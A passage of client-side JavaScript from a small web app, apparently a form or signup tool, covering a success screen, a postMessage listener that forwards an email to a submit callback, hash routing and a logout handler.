    return;
  }
  if(token){renderSubmitLanding(token);return}
  var s=SUCCESS[p.successVariant]||SUCCESS.thanks;
  publicShell('<div class="center"><div class="card" style="text-align:center"><div style="font-size:38px;margin-bottom:8px">✓</div><h2 style="margin-bottom:8px">'+esc(s.t)+'</h2><p class="sub" style="margin:0">'+esc(s.b)+'</p></div></div>');
}

window.addEventListener('message',function(ev){
  if(!ev.data||!ev.data.wm)return;
  if(window.__wmOnSubmit)window.__wmOnSubmit(ev.data.email||'');
});

/* ---------- boot ---------- */
window.addEventListener('hashchange',render);
load();
if(route()==='/logout'){DB.session=false;sessionStorage.removeItem('wm_session');go('/dashboard')}
render();
})();
